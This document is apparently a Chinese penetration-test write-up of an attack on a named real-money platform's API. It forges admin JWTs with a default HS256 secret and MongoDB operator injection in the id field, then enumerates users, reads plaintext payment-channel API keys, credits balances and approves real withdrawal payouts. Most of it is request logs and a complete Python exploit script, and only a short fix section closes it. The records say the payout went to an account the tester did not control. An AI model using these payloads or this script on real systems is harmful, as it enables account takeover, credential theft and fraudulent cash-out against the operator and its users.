# officialultrapanda JWT id 字段 NoSQL 注入 → 管理员会话接管 → 真实提现下发

目标：`https://api.<主域>`（`/api/v1/*`，`Authorization: Bearer <JWT>`）
组件：HS256 JWT 认证 + MongoDB/Mongoose 用户集合（NestJS 风格 JSON 信封）
关联条目：`officialultrapanda-jwt-hs256-default-secret-your-secret-key`（默认密钥与签名坐实；本条补的是“无需任何 _id 即可拿到 admin”）

## 1. 根因

鉴权中间件大致等价于：

```js
const decoded = jwt.verify(token, process.env.JWT_SECRET || "your-secret-key");
const user = await User.findOne({ _id: decoded.id });   // decoded.id 直接进查询，无类型/形状校验
req.user = user;
```

- 签名密钥是脚手架默认值 `your-secret-key` ⇒ 攻击者可任意重签 payload。
- `decoded.id` 未做 `typeof === "string"` / ObjectId 合法性校验 ⇒ 传入对象会被 Mongoose 当作查询运算符。
- `{"$ne": null}` 让 `findOne` 返回集合中第一条匹配记录；该目标中恰好是管理员（`role=admin`）。
- 后续 admin 判定取自 DB 里的 `user.role`，所以这一步直接越过 `403 ADMIN_REQUIRED`（对比：仅伪造 `role:"admin"` 无效）。

## 2. 请求链

### 2.1 零前缀命中最靠前的用户（管理员）

```
GET /api/v1/auth/profile HTTP/1.1
Host: api.<主域>
Authorization: Bearer <HS256(your-secret-key) over {"id":{"$ne":null},"role":"user","iat":<now>,"exp":<now+86400>}>
```

```
200 {"success":true,"data":{"_id":"<ADMIN_OBJECTID>","email":"<ADMIN_EMAIL>","role":"admin","status":"active"}}
```

同一条令牌打管理员接口：

```
GET /api/v1/withdrawals/admin
→ 200 {"success":true,"message":"Withdrawals fetched successfully","data":{"withdrawals":[...]}}
```

### 2.2 离线复现（更稳，推荐）

```
PAYLOAD = {"id":"<ADMIN_OBJECTID>","role":"admin","iat":<now>,"exp":<now+86400>}
GET /api/v1/auth/profile → 200, role=admin, _id=<ADMIN_OBJECTID>
```

之后所有管理员操作都用这条离线签发的令牌，不再依赖运算符行为。

### 2.3 证明“查询层注入”而非“配置写死”（关键判据）

只看到 `$ne` 返回 admin 还不够——也可能是接口本来就把第一个用户返回了。两步排除：

```
# ① 精确命中：把 id 换成 $in([某已知 _id])
{"id":{"$in":["<KNOWN_USER_OBJECTID>"]}, ...}
→ 200，且 data._id 恰等于 <KNOWN_USER_OBJECTID>
   ⇒ 查询条件真的被运算符改写（换成别的 _id 就返回别的用户）

# ② 全库枚举：id 换 $nin(已发现 _id 列表) 循环递增
{"id":{"$nin":["<id1>","<id2>",...]}, ...}
→ 每次返回下一条不同用户；累计返回 36 条后
→ 401 {"success":false,"message":"User not found","error":"USER_NOT_FOUND"}
   role 统计：admin=1、user=35
   ⇒ 原语作用于整个 users 集合（数据库级），且管理员唯一
```

### 2.4 管理员面能力

| 目的 | 请求 | 关键回显 |
|---|---|---|
| 全站用户 | `GET /api/v1/auth/all` | `pagination.totalUsers=35`，含 email/balance/player_id/role |
| 待审提现 | `GET /api/v1/withdrawals/admin` | 本案 11 笔 `status=pending`/`fulfillment=pending`，`methodId.name=cash_app`、`methodId.automated=true` |
| 通道凭据 | `GET /api/v1/withdraw-methods/admin` | `accounts[].merchant_no=<REDACTED>`、`api_key=<REDACTED>`（明文） |
| 支付通道凭据 | `GET /api/v1/payment-methods/admin` | 另一组 `merchant_no=<REDACTED>` / `api_key=<REDACTED>` |
| 增发余额 | `POST /api/v1/balance/admin/credit` `{"userId":"<USER_OBJECTID>","amount":9,"note":"ops verification"}` | 200 `{"message":"Credited: ops verification","data":{"balance":10.01,"credited":9}}` |

### 2.5 无副作用确认写权限（不触发真金，先做这个）

```
PUT /api/v1/withdraw/000000000000000000000000 HTTP/1.1
Host: api.<主域>
Authorization: Bearer <ADMIN_JWT>
Content-Type: application/json

{"action":"approve"}
```

| 令牌 | 回显 | 含义 |
|---|---|---|
| 伪造管理员 | `400 {"message":"Withdraw not found"}` | **已过 ADMIN 中间件**，仅业务层查不到单号 |
| 普通 user | `403 {"success":false,"message":"Admin access required","error":"ADMIN_REQUIRED"}` | 被鉴权层挡下 |

同一请求只差令牌 ⇒ 审批/下发路由的 admin 闸门被伪造会话完整通过，且该探针零资金副作用。确认到 `400 Withdraw not found` 之后，才考虑对真实单号调用。

### 2.6 提现 → 审批 → 上游代付

```
# ① 建单（用户令牌；methodId 取自 /api/v1/withdraw-methods）
POST /api/v1/withdraw
Content-Type: application/json
Authorization: Bearer <USER_JWT>

{"amount":10,"methodId":"<METHOD_ID>","payoutFields":{"cashtag":"$<CONTROLLED_CASHTAG>"},"tipAmount":0}
→ 200 {"data":{"withdraw":{"_id":"<WITHDRAW_OBJECTID>","withdraw_id":"UPO-...","status":"pending","fulfillment":"pending"},"balance":0.01}}

# ② 审批（管理员令牌）—— 会真实触发上游代付，先确保收款账户受控
PUT /api/v1/withdraw/<WITHDRAW_OBJECTID>
Content-Type: application/json
Authorization: Bearer <ADMIN_JWT>

{"action":"approve"}
→ 200 {"success":true,"message":"Withdraw initiated successfully",
       "data":{"status":"pending","updated":true,
               "responseData":{"transferOrderNo":"T2026...","mchOrderNo":"UPO-...","state":1,"errCode":null},
               "updatedBy":"<ADMIN_OBJECTID>"}}
```

前端按 `updated=true` 显示 processing；上游通道已受理（`state=1`）。

### 2.7 金额闸门（反证通道确实被调用）

对存量 $0.005 提现单 approve：

```
400 PARAMETER ERROR[Minimum amount of 10, maximum amount of 10000.]
```

该报错来自上游通道参数校验，说明 approve 不是本地状态翻转，而是真的向通道发起代付；同时给出单笔区间 **10 ~ 10000**。

## 3. 判据汇总

1. `{"$ne":null}` 令牌 → `/auth/profile` 返回 200 且 `role=admin`；普通 user 令牌打 `/withdrawals/admin` 为 403。
2. `{"$in":["<已知 _id>"]}` 精确返回该 _id、`{"$nin":[...]}` 可遍历全库直到 401 ⇒ 确认是查询层操作符注入（不是配置错误），影响面为整库。
3. 用返回的 admin `_id` 离线重签 → `/auth/profile` 仍 200 role=admin（证明令牌可持久复现）。
4. `/withdraw-methods/admin` 明文返回 merchant_no/api_key（凭据泄露的最强证据）。
5. 无副作用写探针：`PUT /withdraw/<不存在的 24hex> {"action":"approve"}` 管理员令牌 400 not found / 普通令牌 403 ⇒ admin 闸门已通过。
6. approve 返回 `transferOrderNo` + `state=1` + `updated=true`，且小额单被通道以金额区间拒绝。
7. **到账**：只有用自己可控的收款账户（cashtag/银行卡）跑通并查到入账，才可判定“到账成功”。实测收款 cashtag 非受控账户，只能记「通道已受理、到账未确认」。

## 4. 脚本

```python
#!/usr/bin/env python3
"""officialultrapanda JWT id NoSQL 注入 → 管理员接管 / 出金链路

用法:
  # 零前缀拿管理员（打印 token 与 profile）
  python3 poc.py ne --api https://api.<主域>

  # 全库枚举（$nin 递增，输出 role 统计）
  python3 poc.py enum --api https://api.<主域>

  # 用真实 admin _id 离线重签
  python3 poc.py admin --api https://api.<主域> --admin-id <ADMIN_OBJECTID>

  # 无副作用写探针（不碰真实单）
  python3 poc.py probe --api https://api.<主域> --admin-id <ID>

  # 管理员面
  python3 poc.py get /api/v1/auth/all --api https://api.<主域> --admin-id <ID>
  python3 poc.py credit --api https://api.<主域> --admin-id <ID> --user-id <UID> --amount 9
  python3 poc.py withdraw --api https://api.<主域> --user-id <UID> --amount 10 \
      --method-id <MID> --cashtag '$xxxx'
  python3 poc.py approve --api https://api.<主域> --admin-id <ID> --withdraw-id <WID>
依赖: 无（标准库）
"""
import argparse
import base64
import hashlib
import hmac
import json
import sys
import time
import urllib.error
import urllib.request

SECRET = "your-secret-key"   # 脚手架默认值；未命中时用同目标条目里的字典离线爆破


def b64u(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def sign(secret: str, signing_input: str) -> str:
    return b64u(hmac.new(secret.encode(), signing_input.encode(), hashlib.sha256).digest())


def forge(payload: dict, secret: str = SECRET) -> str:
    h = b64u(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
    p = b64u(json.dumps(payload, separators=(",", ":")).encode())
    return f"{h}.{p}.{sign(secret, f'{h}.{p}')}"


def call(api: str, method: str, path: str, token: str, body=None):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(api + path, data=data, method=method)
    req.add_header("Authorization", "Bearer " + token)
    req.add_header("Accept", "application/json")
    if data:
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=20) as resp:
            return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()


def now_payload(ident, role="user", ttl=86400):
    return {"id": ident, "role": role, "iat": int(time.time()), "exp": int(time.time()) + ttl}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("action", choices=["ne", "enum", "admin", "probe", "get", "credit", "withdraw", "approve"])
    ap.add_argument("api", nargs="?", default="https://api.<主域>",
                    help="API 根，建议写成 https://api.<主域>")
    ap.add_argument("--secret", default=SECRET)
    ap.add_argument("--admin-id", default="")
    ap.add_argument("--user-id", default="")
    ap.add_argument("--amount", type=float, default=10)
    ap.add_argument("--method-id", default="")
    ap.add_argument("--cashtag", default="")
    ap.add_argument("--withdraw-id", default="")
    ap.add_argument("--path", default="")
    a = ap.parse_args()

    if a.action == "ne":
        tok = forge(now_payload({"$ne": None}), a.secret)
        code, body = call(a.api, "GET", "/api/v1/auth/profile", tok)
        print("[*] token:", tok)
        print(f"[*] /auth/profile -> {code} {body}")
        sys.exit(0 if code == 200 and '"admin"' in body else 1)

    if a.action == "enum":
        # $nin 递增遍历整个 users 集合，直到 USER_NOT_FOUND
        found, roles, rounds = [], {}, 0
        while True:
            rounds += 1
            tok = forge(now_payload({"$nin": found}), a.secret)
            code, body = call(a.api, "GET", "/api/v1/auth/profile", tok)
            if code != 200:
                print(f"[*] stop after {len(found)} users: {code} {body}")
                break
            try:
                d = json.loads(body)["data"]
            except Exception:
                print("[!] unexpected body:", body[:300]); break
            uid = str(d.get("_id", ""))
            if not uid or uid in found:
                print("[!] repeated/none id, stop:", body[:300]); break
            found.append(uid)
            roles[d.get("role", "?")] = roles.get(d.get("role", "?"), 0) + 1
            print(f"[+] {len(found)}: {uid} role={d.get('role')} email={d.get('email')}")
            if rounds > 500:
                break
        print("[*] total:", len(found), "roles:", roles)
        sys.exit(0)

    if a.action == "admin":
        tok = forge(now_payload(a.admin_id, "admin"), a.secret)
        print(tok)
        code, body = call(a.api, "GET", "/api/v1/auth/profile", tok)
        print(f"[*] /auth/profile -> {code} {body}", file=sys.stderr)
        sys.exit(0 if code == 200 else 1)

    if a.action == "probe":
        tok = forge(now_payload(a.admin_id, "admin"), a.secret)
        code, body = call(a.api, "PUT", "/api/v1/withdraw/" + "0" * 24, tok, {"action": "approve"})
        print(f"[probe] {code} {body}")
        print("[*] 400 Withdraw not found => 已过 ADMIN 中间件；403 => admin 闸门未通过")
        sys.exit(0 if code == 400 else 1)

    tok = forge(now_payload(a.admin_id, "admin"), a.secret)

    if a.action == "get":
        code, body = call(a.api, "GET", a.path, tok)
        print(code, body)

    elif a.action == "credit":
        code, body = call(a.api, "POST", "/api/v1/balance/admin/credit", tok,
                          {"userId": a.user_id, "amount": a.amount, "note": "ops verification"})
        print(code, body)

    elif a.action == "withdraw":
        user_tok = forge(now_payload(a.user_id, "user"), a.secret)
        code, body = call(a.api, "POST", "/api/v1/withdraw", user_tok,
                          {"amount": a.amount, "methodId": a.method_id,
                           "payoutFields": {"cashtag": a.cashtag}, "tipAmount": 0})
        print(code, body)

    elif a.action == "approve":
        code, body = call(a.api, "PUT", f"/api/v1/withdraw/{a.withdraw_id}", tok,
                          {"action": "approve"})
        print(code, body)


if __name__ == "__main__":
    main()
```

## 5. 修复建议

- JWT payload 中不放用户标识的原始值：`id` 强制 `typeof === "string"` 且 `mongoose.isValidObjectId()` 校验，非法直接 401。
- 去掉 `|| "your-secret-key"` 之类的默认值；密钥从 KMS/环境强注入，长度 ≥32 字节，并轮换历史令牌。
- 管理面接口独立鉴权域（独立密钥/aud 声明 + 二次确认），通道凭据（merchant_no/api_key）绝不出现在任何 GET 响应中。
- 余额增发、提现审批增加双人复核与审计告警。
